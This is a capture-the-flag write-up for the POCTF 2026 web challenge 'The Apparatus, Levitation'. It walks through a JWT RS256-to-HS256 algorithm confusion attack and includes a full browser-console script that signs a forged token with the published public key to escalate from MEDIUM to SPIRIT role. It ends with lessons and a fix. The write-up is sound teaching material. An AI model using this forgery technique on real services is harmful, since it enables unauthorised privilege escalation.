---
event: POCTF 2026
category: Web
wave: 5
points: 100
status: solved
date: 2026-11-22
tags:
  - ctf/poctf
---

# The Apparatus, Levitation

> [!info] Challenge
> **POCTF 2026** · Web · Wave 5 · 100 pts
> The Liminal Society for Spectral Fellowship runs a parlour portal. Your token opens a **MEDIUM**-role session, but only **SPIRIT**-role subscribers may recover the marker in the transcript. Escalate from MEDIUM to SPIRIT.

*Challenge page*

![Challenge page|700](W5-the%20apparatus%20levitation_1.png)

<br>

> [!quote] Given
> - Target: `https://levitation.pointeroverflowctf.com`
> - `POST /session` with the team token sets a `levitation_session` cookie and opens a MEDIUM session.
> - `/api/transcript` returns MEDIUM content; the marker is SPIRIT-only.

---

## 1 · Recon: the session is a JWT

The `levitation_session` cookie is a JWT, and it is **not** HttpOnly, so `document.cookie` reads it. Decoding it:

```json
// header
{ "alg": "RS256", "typ": "JWT", "kid": "spirit-key-1" }
// payload
{ "team_id": 1511, "nonce": "...", "role": "medium", "iat": ..., "exp": ... }
```

Signed with RS256 (RSA private key, verified with the matching public key). The goal is a token with `"role":"spirit"`, but I don't have the private key. So I look at how verification can be subverted.

Two things the portal hands out make this possible:

- `/.well-known/jwks.json` publishes the public key (`n`, `e`).
- `/parlour` links to **`/spirit-key.pem`**, the public key as a PEM file.

A server publishing its public RSA key as a PEM, on a JWT challenge, is pointing straight at **algorithm confusion**.

---

## 2 · RS256 to HS256 confusion

The attack: flip the header to `"alg":"HS256"` and sign the token with HMAC-SHA256, using the **public key as the HMAC secret**.

Why it works: a verifier that trusts the `alg` field in the token (instead of pinning the expected one) will, on seeing `HS256`, run `HMAC_verify(token, key)` with the same key material it has on hand. For this server that key is the RSA public key, which is public. So I can compute a signature the server accepts, without ever knowing the private key. RS256 verifies with a public key and expects an attacker not to have the private one; HS256 uses the same value as a shared secret, and here that value is published.

Forge it in the browser console on the portal (after opening a MEDIUM session), using Web Crypto for the HMAC:

```js
const enc   = new TextEncoder();
const b64    = s => btoa(unescape(encodeURIComponent(s))).replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');
const b64buf = b => btoa(String.fromCharCode(...new Uint8Array(b))).replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');

// take the current payload, flip the role
const cookie  = document.cookie.match(/levitation_session=([^;]+)/)[1];
const payload = JSON.parse(atob(cookie.split('.')[1].replace(/-/g,'+').replace(/_/g,'/')));
payload.role  = 'spirit';

const pem    = await (await fetch('/spirit-key.pem')).text();   // public key == HMAC secret
const header = { alg: 'HS256', typ: 'JWT', kid: 'spirit-key-1' };
const si     = b64(JSON.stringify(header)) + '.' + b64(JSON.stringify(payload));
const key    = await crypto.subtle.importKey('raw', enc.encode(pem), { name:'HMAC', hash:'SHA-256' }, false, ['sign']);
const sig    = await crypto.subtle.sign('HMAC', key, enc.encode(si));
const forged = si + '.' + b64buf(sig);

document.cookie = 'levitation_session=' + forged + ';path=/';
console.log(await (await fetch('/api/transcript', { credentials:'include' })).json());
```

> [!success] /api/transcript with the forged token
> ```json
> {
>   "ok": true,
>   "role": "spirit",
>   "transcript": [
>     "The apparatus recognises the presence.",
>     "Session record follows.",
>     "Speak, and be heard. Speak, and be not commanded.",
>     "Recovered marker: POCTF{80.1511.SZ6S3VPPA4IDUGXA.RMS3JIH6ULJGXPC2MSIRI62BS5}"
>   ]
> }
> ```

> [!warning] Two details that mattered
> - The HMAC secret is the **exact PEM text as served, trailing newline included**. The trimmed PEM failed verification.
> - `alg:none` was rejected (`401`), so that easier bypass was already patched. The confusion was the intended route.

---

## 🚩 Flag

> [!check] Solved
> `POCTF{80.1511.SZ6S3VPPA4IDUGXA.RMS3JIH6ULJGXPC2MSIRI62BS5}`

---

## 💡 Lessons

> [!tip]- Click to expand
> - **JWT algorithm confusion (RS256 to HS256).** If the verifier picks the algorithm from the token header, an attacker downgrades an asymmetric scheme to a symmetric one and signs with the public key as the HMAC secret.
> - A public key is only "safe to publish" while it is used solely for asymmetric verification. The moment the same bytes can be fed to an HMAC verifier, publishing it (JWKS, a `.pem` file) hands out the signing secret.
> - Recon tells: a readable JWT cookie, `kid` pointing at a keyset, a JWKS endpoint, and especially a public key served as a downloadable file.
> - Match the signature to the exact key representation the server loads. Here that was the PEM string byte-for-byte, newline included.
> - Fix: pin the accepted algorithm at verify time (`algorithms: ['RS256']` only), reject anything else, and never let one key value be usable by both an asymmetric and a symmetric verifier.
> - Related: [[W1-The Shape of Query]], [[W2-Poisoned Well]]
